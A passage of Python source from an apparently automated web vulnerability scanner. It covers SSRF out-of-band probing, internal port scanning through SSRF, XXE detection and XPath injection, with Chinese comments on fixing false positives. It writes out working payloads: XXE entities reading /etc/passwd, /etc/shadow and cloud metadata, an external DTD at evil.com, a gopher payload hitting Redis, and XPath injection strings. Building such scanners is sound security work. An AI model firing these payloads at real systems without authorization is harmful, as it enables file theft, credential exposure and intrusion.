    _SSRF_REPLY_SIGNS: tuple = SSRF_REPLY_SIGNS

    def _ssrf_reply_evidence(self, text: str, payload: str = "") -> str:
        """从响应体里找**只可能来自内网目标**的回显特征。

        返回命中的特征串（截断），找不到返回空串。

        为什么不能用"响应长度变化"代替：那是**恒真判据** ——
        把 payload 注入任意参数，目标页面只要回显该参数，长度就变了。
        实测（hard_lab）：`/input_xss?q=` 因此被报成 `SSRF-疑似(localhost:80)`。
        """
        body = str(text or "")
        if not body:
            return ""
        # 先剥离 payload 的反射形态（原文 / percent-encoded / quote_plus / %40）：
        # 回显 URL 的页面会把 "169.254.169.254"、"metadata.google.internal" 这类
        # **请求侧**字面量原样带进正文，那不是"取回了内网内容"的证据。
        # 判据的分界线：签名必须来自**响应内容**，不能来自**请求**。
        if payload:
            body = self._strip_payload_refl(body, payload)
            if not body.strip():
                return ""
        low = body.lower()
        for sign in self._SSRF_REPLY_SIGNS:
            if sign.lower() in low:
                return sign[:60]
        # 云元数据走既有提取器（它有自己的键表）
        try:
            cm = self._extract_cloud_metadata(body)
            if cm:
                return ("cloud_metadata:%s" % str(cm)[:50])
        except Exception:  # noqa: BLE001 - 提取器异常不影响主判定
            pass
        return ""

    def _extract_cloud_metadata(self, text: str) -> str:
        """提取云元数据内容；**没匹配到就返回空串**。

        ⚠️ 2026-10-28 靶场实测修正：原实现是
            `return '\\n'.join(result[:5]) if result else text[:200]`
        —— 最后那个 `else text[:200]` 让它**永远非空**（返回响应前 200 字节），
        于是任何调用方都会"检测到云元数据"。这是**恒真判据**：
        实测把 `<input value="http://127.0.0.1">` 判成 `cloud_metadata`。
        同类问题在本仓库已出现 4 次（`_chain_upload` / `agent_coordinator`
        上传 / 本文件的长度变化判据 / 本函数），共同点都是"兜底返回值让判据恒真"。
        """
        lines = str(text or "").split('\n')
        result = []
        for line in lines:
            if any(kw in line.lower() for kw in
                   ('ami-id', 'instance-id', 'meta-data', 'user-data')):
                result.append(line)
            if len(result) >= 5:
                break
        return '\n'.join(result[:5]) if result else ""

    # ============================================================
    # OOB 盲打通道（Interactsh，⑦）
    # ============================================================
    OOB_PAYLOADS = [
        ("http://{scan_id}.{domain}/", "OOB-DNS/HTTP外带"),
        ("http://{scan_id}.{domain}/ssrf-probe", "OOB-HTTP路径探测"),
        ("http://{scan_id}.{domain}:80/?q=1", "OOB-HTTP带参探测"),
        ("https://{scan_id}.{domain}/", "OOB-HTTPS外带"),
    ]

    def _gen_scan_token(self) -> str:
        """生成短且唯一的 scan_id 用于 OOB 命中配对"""
        return f"sr{random.randint(100000, 999999)}"

    async def _test_ssrf_oob(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session,
        interactsh_domain: str
    ) -> Optional[Dict]:
        """OOB 盲打：向 url/redirect/file 参数注入 http://<scanid>.<interactsh-domain>/

        判定逻辑：
        1. 注入唯一 scan_id 前缀域名，后端若发起请求会触发 DNS 解析与 HTTP 回调；
        2. 短轮询 Interactsh，命中（DNS/HTTP 回调包含 scan_id）即确认真 SSRF；
        3. 未命中返回 None，交由 verify 阶段 do_oob_poll 钩子做长轮询确认。

        本地回环模式：目标在本机/私网时（settings.oob_base_url 已由 scan_runner
        按目标判定启用），远端外带域不可达 → 注入 http://127.0.0.1:{port}/{scan_id}
        并轮询本机 hits 文件，命中即本地实锤。
        """
        from vulnclaw.config import settings as _st
        _local_base = str(_st.oob_base_url or "").strip().rstrip("/")
        _local_hits = str(getattr(_st, "oob_hits_file", "") or "").strip()
        _local_ldap = local_oob_ldap_base()
        # 2026-10-31 修复（eval_prf 8090 `/ssrf-blind?url=` 唯一 FN）：
        # 旧门槛是 `not (_local_base and _local_ldap)` ⇒ **要求 HTTP 与 LDAP 双通道就绪**。
        # 但两者服务的是不同命中形态：HTTP 路径回连（本函数的 HTTP SSRF 盲打）与
        # LDAP/JNDI 回连（cmdi/log4shell 用）。HTTP 盲打只需要 HTTP 监听器 + hits 文件
        # 即可闭环，与 LDAP 无关。而 scripts/eval_prf.py:_start_local_oob 只起 HTTP
        # 监听器、从不调用 core.oob_channel.enable_local_oob ⇒ `local_oob_ldap_base()`
        # 恒为 "" ⇒ 该门槛恒不成立，本地分支**从未执行过**：盲 SSRF 只能靠响应回显
        # 判定，而 /ssrf-blind 的响应恒为 `<html><body>ok</body></html>`（零回显）⇒ 必然 FN。
        # 修法：本地分支只要求「HTTP 基址 + hits 文件」；LDAP 基址仅用于标注命中通道。
        # fail-closed 语义不变：两者皆无时照样直接 return None，不注入、不猜测。
        _local_ready = bool(_local_base and _local_hits)

        if not interactsh_domain and not _local_ready:
            return None

        from vulnclaw.modules.vuln_scanner.oob_interactsh import get_interactsh_poll

        scan_id = self._gen_scan_token()
        # P0 熔断：外发被封禁时整段跳过——不发注定无回连的注入请求，也不空等轮询
        from vulnclaw.core.oob_channel import is_oob_blocked, target_key_from_url
        _oob_target = target_key_from_url(url)
        if is_oob_blocked(_oob_target):
            logger.debug(f"SSRF OOB 熔断生效，跳过 {url} 的带外盲打")
            return None

        # ===== 本地回环：私网目标用 127.0.0.1 监听器闭环，不走 Interactsh =====
        # 入口条件同上：只要求 HTTP 监听器就绪（`_local_ready`），LDAP 与 HTTP 盲打无关。
        if _local_ready:
            oob_records = []
            for oob_url, desc in (
                (f"{_local_base}/{scan_id}/", "SSRF-本地HTTP回连"),
                (f"{_local_base}/{scan_id}/ssrf-probe", "SSRF-本地路径探测"),
            ):
                attack_url = build_attack_url(url, param, oob_url, parsed_query)
                try:
                    resp = await async_get(attack_url, session=session, timeout=10, no_retry=True, allow_redirects=False)
                    if isinstance(resp, tuple):
                        oob_records.append((oob_url, resp[0]))
                except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                    logger.debug(f"SSRF OOB 请求失败 {oob_url}: {e}")
            if not oob_records:
                return None
            # 命中必须来自 hits 通道的**真实回连**（wait_local_oob 轮询 hits 文件），
            # 不接受"发出去就算命中"——本机不 fetch 时 hits 为空，仍 return None。
            if await wait_local_oob(scan_id, timeout=8):
                return {
                    'url': url,
                    'parameter': param,
                    'payload': oob_records[0][0],
                    'type': 'SSRF-OOB本地回环确认',
                    'severity': 'High',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': (
                        f"本地监听器命中 scan_id={scan_id}"
                        f"（{'HTTP/TCP' if _local_ldap else 'HTTP'} 回连）: "
                        f"{oob_records[0][0]}"
                    ),
                    'diff_ratio': 0.9,
                    'oob_confirmed': True,
                    'method': 'oob_ssrf'
                }
            return None

        # 命中与扫描周期隔离：OOB 命中记录以 scan_id 前缀标识
        oob_records = []

        # 见 docs/records/incidents/2026-09-29-oob-webhook-url-false-negative.md —— webhook 通道的 domain 是 **URL 形态**（`webhook.site/<uuid>`），按 DNS 型模板拼会投递不到该 token 的收件箱 ⇒ 可达 SSRF 一律被误判成待人工复核。故 URL 型通道拼成「<host>/<uuid>/<scan_id>」（与 _poll_webhook「uuid 之后第一段 = token」同口径）；DNS 型沿用原模板。
        _dom = str(interactsh_domain or "").strip()
        if "/" in _dom:
            _host, _uid = _dom.split("/", 1)
            _probe_targets = [
                (f"http://{_host}/{_uid}/{scan_id}/", "OOB-HTTP外带"),
                (f"https://{_host}/{_uid}/{scan_id}/", "OOB-HTTPS外带"),
                (f"http://{_host}/{_uid}/{scan_id}/ssrf-probe", "OOB-HTTP路径探测"),
            ]
        else:
            _probe_targets = [
                (tpl.format(scan_id=scan_id, domain=_dom), d) for tpl, d in self.OOB_PAYLOADS
            ]

        for oob_payload, desc in _probe_targets:
            oob_url = oob_payload
            attack_url = build_attack_url(url, param, oob_url, parsed_query)
            try:
                # 禁跟随重定向：目标若把 url/redirect 参数反射进 Location，
                # 扫描器自身跟随 302 会主动请求 OOB 地址，产生"自回调"并误判实锤。
                resp = await async_get(attack_url, session=session, timeout=10, no_retry=True, allow_redirects=False)
                # OOB 不依赖响应回显：只要请求被服务端处理即可
                if isinstance(resp, tuple):
                    oob_records.append((oob_url, resp[0]))
            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                logger.debug(f"SSRF OOB 请求失败 {oob_url}: {e}")

        if not oob_records:
            return None

        # 短轮询（复用 verify 阶段的 Interactsh 通道）
        try:
            interactions = await asyncio.wait_for(
                get_interactsh_poll(interactsh_domain, timeout=8,
                                    target=_oob_target), timeout=10
            )
        except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug(f"SSRF OOB 轮询失败: {e}")
            interactions = []

        for inter in interactions:
            if not isinstance(inter, dict):
                continue
            raw = str(inter.get("raw-request", ""))
            details = str(inter.get("q-type", "")) + " " + str(inter.get("protocol", ""))
            if scan_id in raw or scan_id in details:
                return {
                    'url': url,
                    'parameter': param,
                    'payload': oob_url,
                    'type': f'SSRF-OOB盲打确认({desc})',
                    'severity': 'High',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': (
                        f"Interactsh 命中 scan_id={scan_id}（{'DNS' if inter.get('q-type') else 'HTTP'}回调）: "
                        f"{raw[:200]}"
                    ),
                    'diff_ratio': 0.9,
                    'oob_confirmed': True,
                    'method': 'oob_ssrf'
                }

        # 短轮询未命中 → 返回 OOB-pending finding，交由 verify 阶段长轮询按 scan_id 配对确认
        # 只有"请求确实发出成功"的探测才产生 pending（防止不可达参数刷报告）
        if not oob_records:
            return None
        return {
            'url': url,
            'parameter': param,
            'payload': oob_records[0][0],
            'type': 'SSRF-OOB盲打待确认(DNS/HTTP外带)',
            'severity': 'Medium',
            'engine_confidence': '中（待OOB确认）',
            'confidence': 'low',
            'evidence': (
                f"已向参数 {param} 注入 Interactsh 探测域名，等待 DNS/HTTP 回调"
                f"（scan_id={scan_id}）"
            ),
            'diff_ratio': 0.3,
            'oob_pending': True,
            'oob_scan_id': scan_id,
            'oob_domain': interactsh_domain,
            'method': 'oob_ssrf'
        }

    # ============================================================
    # 内网端口扫描（增强版）
    # ============================================================

    async def scan_internal_ports(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session,
        ports: List[int] = None
    ) -> List[Dict]:
        """
        通过 SSRF 扫描内网端口

        参数:
            url: 目标 URL
            param: SSRF 参数名
            parsed_query: 原始查询字符串
            session: aiohttp ClientSession
            ports: 要扫描的端口列表
        """
        if ports is None:
            ports = list(self._DEFAULT_INTERNAL_PORTS)

        findings = []

        # ==========================================================================
        # 2026-11-08 判据重写（报告取证事故：70 条里「内网服务发现」类不可复现）
        # ==========================================================================
        # 原判据：`if status < 400 and len(text) > 10:` ⇒ 报 `SSRF-内网服务发现(service)`。
        # 这是**恒真判据**：把 `http://127.0.0.1:<port>` 注入任意参数，只要目标页面把参数
        # 原样回显（`<input value="http://127.0.0.1:6379">`），status 必 < 400、长度必 > 10，
        # 于是 11 个端口全部命中。再看 `_detect_service_by_banner`：banner 匹配不上就返回
        # `port_service_map.get(port, "Unknown")` —— **按端口号猜服务**，与响应内容无关，
        # 却把「Unknown」也当发现写进报告。同一函数在本文件的兄弟判据（`_extract_cloud_metadata`
        # 的 `else text[:200]`）曾犯过完全一样的错。
        #
        # 现在必须同时满足三条：
        #   ① 是服务端真实输出（控制面哨兵不算）；
        #   ② 响应体里出现 `_ssrf_reply_evidence` 的真回显特征（只有真被取回才会有）；
        #   ③ 与**对照端口**的响应不同（对照取一个几乎必然关闭的端口）。
        # 三条任一不满足 ⇒ 不报（fail-closed），只留 debug。
        control_text = await self._control_probe_text(url, param, parsed_query, session)

        for port in ports:
            payload = f"http://127.0.0.1:{port}"
            test_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(test_url, session=session, timeout=5)

                if isinstance(resp, tuple):
                    status, text = resp[0], resp[1]
                else:
                    status, text = resp.status, await resp.text()

                text = text if isinstance(text, str) else ""

                # ① 控制面哨兵（[REQUEST-FAILED] / Blocked by egress/ 等）不是服务端输出
                if not is_server_output(status, text):
                    self.log_debug(f"内网端口 {port}: 非服务端响应 (status={status})，跳过")
                    continue

                # ③ 与对照端口同形 ⇒ 无法区分「端口开着」与「页面在回显参数」
                if control_text is not None and text == control_text:
                    self.log_debug(f"内网端口 {port}: 与对照端口响应完全相同 ⇒ 回显，不判")
                    continue

                # ② 必须拿到只可能来自内网目标的回显特征
                evidence_hit = self._ssrf_reply_evidence(text, payload)
                if not evidence_hit:
                    self.log_debug(
                        f"内网端口 {port}: status={status} 但无内网回显特征 "
                        f"⇒ 不足以证明出站（回显/长度变化不算），不判")
                    continue

                service = self._detect_service_by_banner(text, port)
                findings.append({
                    'url': url,
                    'parameter': param,
                    'payload': payload,
                    'port': port,
                    'service': service,
                    'type': f'SSRF-内网服务发现({service})',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': (
                        f"端口 {port} 的回显含内网目标特征 `{evidence_hit}`，"
                        f"且与对照端口响应不同 —— 服务端确实发起了对该端口的请求"
                    ),
                    'diff_ratio': 0.5,
                    'ssrf_reply_evidence': evidence_hit,
                })
            except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                logger.debug("suppressed exception (engine audit)")

        return findings

    #: 内网端口枚举的默认端口表（保持原值，行为兼容）
    _DEFAULT_INTERNAL_PORTS = (22, 80, 443, 3306, 5432, 6379, 27017, 9200, 9092, 2181, 11211)

    #: 对照端口：选一个几乎必然关闭的高位端口，用于证明「响应差异来自端口本身」
    _CONTROL_PORT = 6553

    async def _control_probe_text(
        self, url: str, param: str, parsed_query: str, session,
    ) -> Optional[str]:
        """取对照端口的响应体，作为「页面在回显参数」的基线。

        对照不通（服务端报错/超时）时返回 None —— 此时无法做同形比对，
        判据退化为「仍须有 `_ssrf_reply_evidence` 真特征」，不会因此放宽。
        """
        try:
            payload = f"http://127.0.0.1:{self._CONTROL_PORT}"
            ctrl_url = build_attack_url(url, param, payload, parsed_query)
            resp = await async_get(ctrl_url, session=session, timeout=5)
            if isinstance(resp, tuple):
                status, text = resp[0], resp[1]
            else:
                status, text = resp.status, await resp.text()
            text = text if isinstance(text, str) else ""
            if not is_server_output(status, text):
                return None
            return text
        except Exception:  # noqa: BLE001 - 对照失败不阻断主判定
            return None

    def _detect_service_by_banner(self, text: str, port: int) -> str:
        """根据 Banner 和端口检测服务类型"""
        text_lower = text.lower()

        # 基于端口
        port_service_map = {
            22: 'SSH',
            3306: 'MySQL',
            5432: 'PostgreSQL',
            6379: 'Redis',
            27017: 'MongoDB',
            9200: 'Elasticsearch',
            9092: 'Kafka',
            2181: 'Zookeeper',
            11211: 'Memcached',
            80: 'HTTP',
            443: 'HTTPS',
            8080: 'HTTP-Alt',
        }

        # 基于 Banner
        banner_map = {
            'ssh': 'SSH',
            'mysql': 'MySQL',
            'postgresql': 'PostgreSQL',
            'redis': 'Redis',
            'mongodb': 'MongoDB',
            'elasticsearch': 'Elasticsearch',
            'kafka': 'Kafka',
            'zookeeper': 'Zookeeper',
            'memcached': 'Memcached',
        }

        for banner, service in banner_map.items():
            if banner in text_lower:
                return service

        # 2026-11-08：不再 `return port_service_map.get(port, "Unknown")`。
        # 按端口号返回服务名与响应内容无关（端口 6379 有响应 ≠ 那是 Redis），
        # 而 "Unknown" 被当发现写进报告更是纯噪声。三种文件头特征也补上：
        # 它们只可能来自被取回的目标文件。
        file_map = {
            "root:x:0:0": "Linux-/etc/passwd",
            "[fonts]": "Windows-win.ini",
            "ssh-2.0-": "SSH",
        }
        for sign, service in file_map.items():
            if sign in text_lower:
                return service

        return 'Unknown'


class XXEEngine(BaseEngine):
    name = "xxe"
    description = "XXE XML外部实体注入检测引擎"

    priority_params = [
        "xml", "data", "payload", "body", "content",
        "soap", "wsdl", "xsd", "dtd", "entity",
        "document", "request", "message", "envelope"
    ]

    payloads = [
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>', "Linux passwd"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/hosts">]><root>&xxe;</root>', "Linux hosts"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><root>&xxe;</root>', "Linux shadow"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root>&xxe;</root>', "Windows win.ini"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///c:/windows/system32/drivers/etc/hosts">]><root>&xxe;</root>', "Windows hosts"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///proc/self/environ">]><root>&xxe;</root>', "Linux environ"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://127.0.0.1:80/">]><root>&xxe;</root>', "内网HTTP探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>', "AWS元数据探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://metadata.google.internal/">]><root>&xxe;</root>', "GCP元数据探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]><root/>', "参数实体-passwd"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "http://127.0.0.1:80/">%xxe;]><root/>', "参数实体-HTTP"),
        ('<?xml version="1.0"?><!DOCTYPE root SYSTEM "http://evil.com/xxe.dtd"><root>&xxe;</root>', "外部DTD"),
        ('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>', "UTF-8编码"),
        ('<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>', "UTF-16编码"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">]><root>&xxe;</root>', "PHP Base64编码"),
        ('<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd"/></root>', "XInclude passwd"),
        ('<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="http://127.0.0.1:80/"/></root>', "XInclude HTTP"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://{{interactsh-domain}}">]><root>&xxe;</root>', "SSRF外带"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/_*2%0d%0a$4%0d%0ainfo%0d%0a">]><root>&xxe;</root>', "gopher协议-Redis"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa">]><root>&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;</root>', "实体爆炸-DoS"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///nonexistent">]><root>&xxe;</root>', "错误信息探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://127.0.0.1:9999/">]><root>&xxe;</root>', "端口探测"),
    ]

    # ==========================================================================
    # 2026-11-08 重写（报告取证事故：XXE 类条目 100% 不可复现）
    # ==========================================================================
    # 原表里有 8 个**恒真**成员：`DOCTYPE` / `ENTITY` / `SYSTEM` / `<?xml` 是我们
    # 自己 payload 的组成部分，目标只要回显参数就命中；`Connection refused` /
    # `Connection timed out` / `Unknown host` 是任意服务的通用网络错误文案；
    # `Redis` / `MySQL` / `PostgreSQL` / `MongoDB` 是任意页面都可能出现的普通词。
    # 现在只留「只可能来自被取回文件/被真正出站」的特征串。
    XXE_INDICATORS = [
        'root:x:0:0', 'root:*:0:0', 'nobody:x:', 'daemon:/usr/sbin',
        'bin/bash', '[boot loader]', '[operating systems]',
        'Windows Registry', 'HKEY_LOCAL_MACHINE',
        'DB_PASSWORD=', 'SECRET_KEY=',
        'java.io.FileNotFoundException',
        'Cannot find the declaration of element',
        'ami-id', 'instance-id', 'iam/security-credentials',
        'computeMetadata', 'metadata.google.internal',
    ]

    # 安全加固响应的显式拒绝语义（fail-closed：这是"未中招"的证据，不是漏洞特征）。
    # 典型：Java 禁用 DOCTYPE 后返回 "DOCTYPE is disallowed when the feature
    # http://apache.org/xml/features/disallow-doctype-decl set to true"，
    # 其中 "DOCTYPE" 字样命中过泛的 XXE_INDICATORS，曾被误判为 XXE 实锤。
    SAFE_XXE_REJECTION_MARKERS = [
        'disallow-doctype',
        'doctype is disallowed',
        'doctype is not allowed',
        'doctype is forbidden',
        'doctype disabled',
        'external entities are disabled',
        'entity expansion disabled',
        'xxe protection',
    ]

    @classmethod
    def _is_safe_xxe_rejection(cls, text: str) -> bool:
        if not text:
            return False
        t = text.lower()
        return any(m in t for m in cls.SAFE_XXE_REJECTION_MARKERS)

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        if isinstance(normal_resp, tuple):
            _normal_status, normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)
        interactsh_domain = kwargs.get('interactsh_domain', None)

        if not await self._is_xml_target(url, param, normal_text, session):
            self.log_debug(f"目标 {url} 不像是 XML 接口，跳过 XXE 检测")
            return None

        payloads = self.reorder_payloads_by_param(param)

        if interactsh_domain:
            processed_payloads = []
            for payload, desc in payloads:
                if '{{interactsh-domain}}' in payload:
                    new_payload = payload.replace('{{interactsh-domain}}', interactsh_domain)
                    processed_payloads.append((new_payload, f"{desc}(外带)"))
                else:
                    processed_payloads.append((payload, desc))
            payloads = processed_payloads

        if is_static:
            payloads = payloads[:8]

        # ==========================================================================
        # 2026-11-08 新增良性对照基线
        # ==========================================================================
        # 没有这条基线就无法区分「服务端解析了 XML 并取回文件」与「服务端只是把
        # 请求体原样吐回来」。对照体与攻击体同形（同样的 XML 声明/包裹），只是不含
        # DOCTYPE/ENTITY —— 若两者响应完全一致，说明服务端对 XML 内容毫无区分力，
        # 任何差异都只能来自字符串拼接，不构成 XXE 证据。
        _benign_xml = '<?xml version="1.0"?><root>vulnclaw_benign_probe</root>'
        _benign_text = None
        try:
            if '?' in url or param:
                _b_url = build_attack_url(url, param, _benign_xml, parsed_query)
                _b_resp = await async_get(
                    _b_url, session=session,
                    headers={'Content-Type': 'application/xml'},
                    timeout=settings.timeout,
                )
            else:
                _b_resp = await async_post(
                    url, data=_benign_xml,
                    headers={'Content-Type': 'application/xml'},
                    session=session, timeout=settings.timeout,
                )
            if isinstance(_b_resp, tuple):
                _b_st, _b_tx = _b_resp[0], _b_resp[1]
            else:
                _b_st, _b_tx = _b_resp.status, await _b_resp.text()
            if is_server_output(_b_st, _b_tx):
                _benign_text = _b_tx if isinstance(_b_tx, str) else None
        except Exception:  # noqa: BLE001 - 对照失败不阻断主判定（判据退化为更强要求）
            _benign_text = None

        for payload, desc in payloads:
            if compliant:
                await asyncio.sleep(0.3)

            content_types = [
                'application/xml',
                'text/xml',
                'application/soap+xml',
                'application/x-www-form-urlencoded',
            ]

            for content_type in content_types[:2]:
                try:
                    headers = {'Content-Type': content_type}

                    if '?' in url or param:
                        attack_url = build_attack_url(url, param, payload, parsed_query)
                        resp = await async_get(attack_url, session=session, headers=headers, timeout=settings.timeout)
                    else:
                        # 尝试直接POST XML，同时也尝试JSON包裹的XML
                        resp = await async_post(
                            url,
                            data=payload,
                            headers=headers,
                            session=session,
                            timeout=settings.timeout
                        )
                        # 如果post失败，尝试JSON格式
                        if isinstance(resp, tuple) and resp[0] >= 400:
                            json_payload = {"xml": payload}
                            resp = await async_post(
                                url,
                                json=json_payload,
                                headers={'Content-Type': 'application/json'},
                                session=session,
                                timeout=settings.timeout
                            )

                    if isinstance(resp, tuple):
                        status, text = resp[0], resp[1]
                    else:
                        status, text = resp.status, await resp.text()

                    waf_type = await self.detect_waf(text)
                    if waf_type:
                        self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                        bypass_result = await self.try_waf_bypass(
                            url, param, payload, parsed_query, session,
                            waf_type, normal_resp
                        )
                        if bypass_result:
                            return bypass_result
                        continue

                    if not is_server_output(status, text):
                        self.log_debug(f"XXE: 非服务端响应 (status={status})，跳过")
                        continue

                    # 与良性 XML 对照同形 ⇒ 服务端对 XML 内容无区分力，
                    # 任何「命中」都只是字符串拼接的产物。
                    if _benign_text is not None and text == _benign_text:
                        self.log_debug(
                            f"XXE: 与良性 XML 对照响应完全相同 ⇒ 回显，不判 ({desc})")
                        continue

                    if self._has_xxe_indicator(text, payload):
                        # 安全加固响应（显式禁用 DOCTYPE/外部实体）本身含 "DOCTYPE"
                        # 等字样，但恰是"未中招"的证据 —— fail-closed 跳过，防把
                        # 加固响应误判为 XXE 实锤。
                        if self._is_safe_xxe_rejection(text):
                            self.log_debug(
                                "响应为安全拒绝语义（DOCTYPE/外部实体被禁用），跳过 XXE 判定"
                            )
                            continue
                        evidence = self._extract_xxe_evidence(text, payload)
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'XXE({desc})',
                            'engine_confidence': '高',
                            'confidence': 'high',
                            'evidence': evidence,
                            'diff_ratio': 0.5
                        }

                    # Base64 型：只有「响应整段是 base64」且**不是**原样回显时才判；
                    # 且必须与良性对照不同（否则是把我们自己的 payload 编码回来了）。
                    if self._is_base64_content(text) and not is_likely_reflection(text, payload):
                        if _benign_text is None or text != _benign_text:
                            return {
                                'url': url,
                                'parameter': param,
                                'payload': payload,
                                'type': f'XXE-Base64编码({desc})',
                                'engine_confidence': '高',
                                'confidence': 'high',
                                'evidence': f"检测到 Base64 编码内容: {text[:100]}...",
                                'diff_ratio': 0.5,
                                'base64_encoded': True
                            }

                    # 2026-11-08：删掉「长度变化 > 100 ⇒ XXE-疑似」分支。
                    # 那是恒真判据：注入一段比原参数长得多的 XML，长度必然变化；
                    # 真实扫描里它把每个 XML 参数都报成 XXE（同文件 SSRF 段落
                    # 2026-10-28 已因同一原因删过一次）。长度变化只能当线索，
                    # 不能单独产 finding —— 拿不到真特征就不报（fail-closed）。

                except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                    self.log_debug(f"XXE 检测异常 {param}: {e}")

        return None

    async def _is_xml_target(self, url: str, param: str, normal_text: str, session) -> bool:
        xml_params = ['xml', 'data', 'payload', 'soap', 'wsdl', 'xsd', 'dtd']
        if any(p in param.lower() for p in xml_params):
            return True

        try:
            resp = await async_get(url, session=session, timeout=5)
            if isinstance(resp, tuple):
                headers = resp[2] if len(resp) > 2 else {}
            else:
                headers = resp.headers
            content_type = headers.get('Content-Type', '')
            if 'xml' in content_type.lower() or 'soap' in content_type.lower():
                return True
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug("suppressed exception (engine audit)")

        if normal_text and ('<?xml' in normal_text or '<soap' in normal_text.lower()):
            return True

        return False

    def _has_xxe_indicator(self, text: str, payload: str = "") -> bool:
        """响应里是否有**非回声**的 XXE 特征。

        2026-11-08：必须传 payload —— 目标把 XML 原样回显时（`<textarea><?xml...`）
        响应里当然会出现 XML 关键字与实体名，那不是解析证据。这里统一走
        `find_signature_outside_payload`（区间排除法），只认落在反射区间之外的命中。
        """
        if not text:
            return False
        return bool(find_signature_outside_payload(text, self.XXE_INDICATORS, payload))

    def _extract_xxe_evidence(self, text: str, payload: str) -> str:
        file_indicators = ['root:', 'nobody:', 'daemon:', 'bin:', 'sys:', 'games:', 'man:', 'lp:', 'mail:', 'news:']
        for indicator in file_indicators:
            if indicator in text:
                lines = text.split('\n')
                for line in lines:
                    if indicator in line:
                        return line[:200]

        error_indicators = ['java.io.FileNotFoundException', 'No such file', 'Connection refused']
        for indicator in error_indicators:
            if indicator in text:
                start = max(0, text.find(indicator) - 20)
                end = min(len(text), text.find(indicator) + 100)
                return text[start:end]

        return text[:200]

    def _is_base64_content(self, text: str) -> bool:
        base64_pattern = r'^[A-Za-z0-9+/=]+$'
        lines = text.split('\n')
        base64_lines = 0
        for line in lines:
            line = line.strip()
            if len(line) > 20 and re.match(base64_pattern, line):
                base64_lines += 1
                if base64_lines > 3:
                    return True
        return False

    async def check_xpath_injection(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session
    ) -> Optional[Dict]:
        if not await self._is_xml_target(url, param, normal_resp[1] if isinstance(normal_resp, tuple) else '', session):
            return None

        xpath_payloads = [
            ("' OR '1'='1", "XPath OR注入"),
            ("' OR 1=1 OR '1'='1", "XPath OR注入2"),
            ("' or 'a'='a", "XPath OR注入3"),
            ("']|//*|/*|//*", "XPath Union"),
            ("'] | //* | /*", "XPath Union2"),
            ("' and 1=1 and '1'='1", "XPath AND注入"),
            ("' and 1=2 and '1'='1", "XPath AND注入2"),
            ("' or position()=1", "XPath位置注入"),
            ("' or count(/*)=1", "XPath计数注入"),
            ("' or substring(//user[1]/password,1,1)='a", "XPath布尔盲注"),
        ]

        for payload, desc in xpath_payloads:
            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout)
                if isinstance(resp, tuple):
                    status, text = resp[0], resp[1]
                else:
                    status, text = resp.status, await resp.text()

                xpath_errors = [
                    'XPath', 'xpath',
                    'Invalid predicate',
